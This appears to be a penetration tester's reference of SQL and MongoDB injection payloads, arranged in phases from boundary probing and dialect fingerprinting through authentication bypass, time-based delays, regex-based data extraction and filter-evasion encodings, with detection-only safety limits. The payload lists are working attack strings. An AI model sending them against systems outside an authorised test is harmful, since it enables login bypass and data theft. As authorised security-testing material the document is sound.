# SQL & NoSQL Injection Payloads

Detection and confirmation only. Favour the least invasive payload that
produces a reliable signal, and stop once the class is confirmed. Never use
data-modifying payloads (`DROP`, `UPDATE`, `DELETE`, stacked statements).

## Phase 1: Boundary probing

Start here. Send one at a time and compare against the baseline.

### String delimiters
```
'
''
"
`
```

### Parentheses and structure
```
')
"))
') OR ('1'='1
```

### Comments (dialect-dependent)
```
-- (MySQL, PostgreSQL, MSSQL, SQLite — requires trailing space in MySQL)
#  (MySQL only)
/**/ (all dialects — inline comment)
```

### Interpretation

- **Error appears:** the input is inside a SQL context. Note the error text
  for dialect identification.
- **Identical response:** the metacharacter is escaped or the input is
  parameterised. Move to the next candidate.
- **Different status/length but no error:** possible boolean signal. Move to
  Phase 2.
- **WAF block:** record as `blocked`; do not brute-force through.

## Phase 2: Boolean confirmation

Requires a successful boundary probe first. Send paired true/false conditions
and confirm that the response diverges consistently:

### Inline boolean (string context)
```
' AND '1'='1        (true — should match baseline)
' AND '1'='2        (false — should differ)
```

### Inline boolean (numeric context)
```
1 AND 1=1           (true)
1 AND 1=2           (false)
```

### OR variants (use cautiously — can return all rows)
```
' OR '1'='1
' OR 1=1 --
```

### Parenthesised
```
') AND ('1'='1
') AND ('1'='2
```

### Interpretation

- Consistent divergence across 2+ repeats = confirmed boolean-based injection.
- Flaky divergence = likely noise (caching, timing, rate limiting). Not confirmed.

## Phase 3: Dialect identification

Once injection is confirmed, use dialect-specific functions to identify the
engine. These are read-only and non-destructive:

### MySQL / MariaDB
```
' AND SLEEP(0)=0 --              (no delay = MySQL and function exists)
' UNION SELECT @@version --       (returns version string)
' AND (SELECT 1 FROM dual) --     (errors — MySQL has no dual)
```

Error signatures:
- `You have an error in your SQL syntax`
- `SQLSTATE[42000]`
- `Unknown column`

### PostgreSQL
```
' AND 1=CAST('1' AS INTEGER) --  (CAST is standard but PG-specific syntax)
' UNION SELECT version() --       (returns PG version)
';SELECT pg_sleep(0)--            (function existence check, no delay)
```

Error signatures:
- `ERROR: syntax error at or near`
- `unterminated quoted string at or near`
- `invalid input syntax for type`

### Microsoft SQL Server
```
' AND @@SERVERNAME IS NOT NULL -- (MSSQL-specific global variable)
' UNION SELECT @@version --       (returns MSSQL version string)
```

Error signatures:
- `Unclosed quotation mark after the character string`
- `Incorrect syntax near`
- `An expression of non-boolean type specified`

### SQLite
```
' AND sqlite_version() IS NOT NULL --
' UNION SELECT sqlite_version() --
```

Error signatures:
- `SQLITE_ERROR`
- `near "...": syntax error`
- `unrecognized token`

### Oracle
```
' AND 1=1 FROM dual --            (Oracle requires FROM dual)
' UNION SELECT NULL FROM dual --
```

Error signatures:
- `ORA-00933: SQL command not properly ended`
- `ORA-01756: quoted string not properly terminated`

## Phase 4: Union column count

Only when union-based injection is viable and you need to demonstrate data
access with minimal proof:

```
' ORDER BY 1 --
' ORDER BY 2 --
' ORDER BY 3 --                   (increment until error — column count = last success)
' UNION SELECT NULL --
' UNION SELECT NULL, NULL --       (match the column count)
```

Stop at version string or a single value. Do not enumerate tables.

## Phase 5: Auth bypass payloads

For login forms only. Match the content type the application expects.

### SQL auth bypass
```
' OR 1=1 --
admin' --
' OR '1'='1
admin'/*
' OR 1=1 #
" OR ""="
```

### JSON body format
```json
{"email":"' OR 1=1 --","password":"x"}
{"email":"admin'--","password":"x"}
```

### Confirm

Auth bypass is confirmed when the response contains an authentication artifact
(Set-Cookie with a session token, a JWT, a redirect to a dashboard) that the
baseline failed-login response does not contain.

## Phase 6: Time-based payloads (last resort)

Only use when no other signal is available. Require **>3 seconds** differential
and repeat with a control (identical request without the sleep) to rule out
network jitter.

### MySQL
```
' OR SLEEP(5) --
' AND IF(1=1, SLEEP(5), 0) --
```

### PostgreSQL
```
' OR pg_sleep(5) --
'; SELECT pg_sleep(5) --
```

### MSSQL
```
'; WAITFOR DELAY '0:0:5' --
' AND 1=1; WAITFOR DELAY '0:0:5' --
```

### SQLite

SQLite has no native sleep function. Heavy computation can approximate a delay
but is unreliable. Prefer boolean or error-based testing:

```
' AND 1=randomblob(500000000) --  (CPU-bound, not a clean delay)
```

### Oracle
```
' AND DBMS_LOCK.SLEEP(5) IS NOT NULL --
```

## NoSQL operator injection payloads (MongoDB)

These exploit applications that pass user-controlled JSON directly into
MongoDB query operators without type validation.

### Auth bypass operators
```json
{"username":"admin","password":{"$ne":""}}
{"username":{"$ne":"invalid"},"password":{"$ne":"invalid"}}
{"username":{"$in":["admin","administrator","root"]},"password":{"$ne":""}}
{"username":"admin","password":{"$gt":""}}
{"username":{"$regex":"^adm"},"password":{"$ne":""}}
```

### URL-encoded operator injection

For form-based inputs that are processed as query parameters:

```
username=admin&password[$ne]=
username[$ne]=invalid&password[$ne]=invalid
username[$in][]=admin&username[$in][]=root&password[$ne]=
username[$regex]=^admin&password[$gt]=
```

### Data extraction operators
```json
{"username":{"$regex":"^a"},"password":{"$ne":""}}
```
Increment the regex character by character to extract values. Stop after
confirming the class — do not extract full credentials.

### Interpretation

- Operator injection is confirmed when the operator changes the query result
  (auth bypass, different data returned) and a plain string value does not.
- URL-encoded and JSON forms should both be tested — some frameworks parse
  `param[$op]=val` into nested objects automatically.

## NoSQL syntax injection payloads (MongoDB)

For applications using `$where` or string-based MongoDB queries.

### Boundary probing
```
'
"
`
;
$Foo
\xYZ
```

### Boolean conditions
```
' && 1 && 'x        (true — should match baseline)
' && 0 && 'x        (false — should differ from baseline)
```

### Always-true override
```
'||'1'=='1
```

### Null byte truncation
```
'\u0000                (may terminate the query string, dropping trailing conditions)
```

### Interpretation

- Consistent boolean divergence confirms syntax injection.
- Null byte truncation that changes results confirms query string manipulation.
- The root cause is string concatenation into the query — the fix is
  parameterised queries and explicit type validation.

## Encoding variants

When a WAF or input filter blocks the raw payload, try one encoding variant
before recording as `blocked`. Do not brute-force through:

```
%27                   (URL-encoded single quote)
%2527                 (double URL-encoded)
\u0027                (Unicode escaped)
%bf%27                (multi-byte encoding — GBK/UTF-8 mismatch)
```

## Safety reminders

- Detection and confirmation only. Never dump data beyond minimal proof.
- Never use `DROP`, `UPDATE`, `DELETE`, `INSERT`, or stacked statements.
- NoSQL always-true conditions in write contexts can cause data loss — avoid
  `$ne` probes on update/delete endpoints.
- URL-encode payloads for query parameters; JSON-escape for JSON bodies.
- Bound requests with `--max-time`; one decisive probe beats a flood.
